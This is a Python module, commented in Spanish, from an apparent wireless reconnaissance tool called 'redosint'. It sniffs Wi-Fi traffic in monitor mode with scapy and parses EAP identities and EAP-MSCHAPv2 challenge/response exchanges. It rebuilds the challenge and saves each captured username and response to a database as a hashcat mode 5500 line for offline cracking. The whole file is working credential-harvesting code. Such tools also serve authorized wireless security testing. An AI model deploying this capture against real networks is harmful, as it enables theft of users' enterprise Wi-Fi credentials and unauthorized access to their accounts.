# Archivo: mschapv2.py
# Ruta: redosint/modules/mschapv2.py
"""Parser pasivo de EAP-MSCHAPv2 (type 26) -> hashcat 5500."""

import hashlib
import logging
import sys
import threading
import time

from scapy.all import AsyncSniffer
from scapy.layers.dot11 import Dot11
from scapy.layers.eap import EAP

from .. import db
from ..util import norm_mac, ts

log = logging.getLogger("redosint.mschapv2")

EAP_MSCHAPV2 = 26
EAP_REQUEST = 1
EAP_RESPONSE = 2
OP_CHALLENGE = 1
OP_RESPONSE = 2
TTL = 30.0

STATS_DEFAULT = {
    "frames": 0, "challenges": 0, "responses": 0, "mschap": 0,
    "line_ok": 0, "sin_challenge": 0, "sin_username": 0,
    "corto": 0, "error": 0,
}


def reset_stats():
    return dict(STATS_DEFAULT)


def _eap_payload(eap):
    try:
        return bytes(eap.payload)
    except Exception:
        return b""


def _name(raw):
    return raw.rstrip(b"\x00").decode("utf-8", "replace").strip()


def _mschap_challenge(peer, auth, username):
    return hashlib.sha1(peer + auth + username.encode("utf-8", "replace")).digest()[:8]


def _line(username, response, challenge):
    return f"{username}::::{response.hex()}:{challenge.hex()}"


def _store(c, cfg, bssid, sta, username, challenge, response, stats,
           pcap_file=None, frame_no=None):
    now = ts()
    line = _line(username, response, challenge)
    c.execute("""
        INSERT INTO wifi_cred(kind,bssid,sta,username,challenge,response,line,
                              hashcat_mode,run_id,hits,first_ts,last_ts,
                              pcap_file,frame_no)
        VALUES('mschap',?,?,?,?,?,?,5500,?,1,?,?,?,?)
        ON CONFLICT(bssid,sta,username) WHERE kind='mschap' DO UPDATE SET
            hits=wifi_cred.hits+1,
            last_ts=excluded.last_ts,
            challenge=excluded.challenge,
            response=excluded.response,
            line=excluded.line,
            pcap_file=COALESCE(wifi_cred.pcap_file, excluded.pcap_file),
            frame_no=COALESCE(wifi_cred.frame_no, excluded.frame_no)
    """, (bssid, sta, username, challenge.hex(), response.hex(), line,
          getattr(cfg, "run_id", None), now, now, pcap_file, frame_no))
    stats["mschap"] += 1
    stats["line_ok"] += 1


def _commit(c, state, force=False):
    state.setdefault("pending", 0)
    state.setdefault("last_commit", time.monotonic())
    state["pending"] += 1
    now = time.monotonic()
    if force or state["pending"] >= 50 or now - state["last_commit"] >= 1.0:
        c.commit()
        state["pending"] = 0
        state["last_commit"] = now


def handle(c, pkt, cfg, state, stats=None, sink=None):
    pcap_file = frame_no = None
    if sink is not None:
        pcap_file, frame_no = sink.write(pkt)
    stats = stats if stats is not None else reset_stats()
    d = pkt.getlayer(Dot11)
    eap = pkt.getlayer(EAP)
    if d is None or eap is None:
        return
    eap_type = int(eap.type)
    eap_code = int(eap.code)

    if eap_type == 1 and eap_code == EAP_RESPONSE:      # EAP-Identity
        bssid, sta = norm_mac(d.addr1), norm_mac(d.addr2)
        ident = _name(_eap_payload(eap))
        if bssid and sta and ident:
            state.setdefault("identity", {})[(bssid, sta)] = ident
        return
    if eap_type != EAP_MSCHAPV2:
        return

    payload = _eap_payload(eap)
    if len(payload) < 5:
        stats["corto"] += 1
        return
    stats["frames"] += 1

    if eap_code == EAP_REQUEST:
        bssid, sta = norm_mac(d.addr2), norm_mac(d.addr1)
    elif eap_code == EAP_RESPONSE:
        bssid, sta = norm_mac(d.addr1), norm_mac(d.addr2)
    else:
        return
    if not bssid or not sta:
        return

    opcode = payload[0]
    value_size = payload[4]
    if len(payload) < 5 + value_size:
        stats["corto"] += 1
        return
    value = payload[5:5 + value_size]
    name = _name(payload[5 + value_size:])
    now = time.monotonic()

    for k, v in list(state.setdefault("challenges", {}).items()):
        if now - v["ts"] > TTL:
            state["challenges"].pop(k, None)

    if opcode == OP_CHALLENGE and eap_code == EAP_REQUEST:
        if value_size < 16:
            stats["corto"] += 1
            return
        state["challenges"][(bssid, sta)] = {"auth": value[:16], "ts": now}
        stats["challenges"] += 1
        _commit(c, state)
        return

    if opcode == OP_RESPONSE and eap_code == EAP_RESPONSE:
        stats["responses"] += 1
        if value_size < 49:
            stats["corto"] += 1
            return
        peer = value[:16]
        response = value[24:48]
        username = name or state.setdefault("identity", {}).get((bssid, sta), "")
        if not username:
            stats["sin_username"] += 1
            return
        challenge_state = state["challenges"].get((bssid, sta))
        if not challenge_state:
            stats["sin_challenge"] += 1
            return
        challenge = _mschap_challenge(peer, challenge_state["auth"], username)
        _store(c, cfg, bssid, sta, username, challenge, response, stats,
               pcap_file, frame_no)
        _commit(c, state)
        return



def start(cfg, stop, sink=None):
    c = db.conn(cfg.db, "mschap")
    state = {"challenges": {}, "identity": {},
             "pending": 0, "last_commit": time.monotonic()}
    stats = reset_stats()
    def _prn(pkt):
        try:
            handle(c, pkt, cfg, state, stats, sink)
        except Exception:
            stats["error"] += 1
            log.exception("error procesando frame MSCHAPv2")

    kwargs = {"iface": cfg.mon, "prn": _prn, "store": 0}
    if sys.platform != "linux" and cfg.mon:
        kwargs["monitor"] = True
    sniffer = AsyncSniffer(**kwargs)
    sniffer.start()

    def report():
        while not stop["v"]:
            time.sleep(1)
        try:
            c.commit()
        except Exception:
            log.debug("commit final mschap", exc_info=True)
        print(f"[mschap] challenges={stats['challenges']} "
              f"responses={stats['responses']} filas={stats['mschap']} "
              f"sin_challenge={stats['sin_challenge']} "
              f"sin_username={stats['sin_username']} corto={stats['corto']}")

    threading.Thread(target=report, daemon=True).start()
    print(f"[mschap] parser pasivo en {cfg.mon}")
    return sniffer
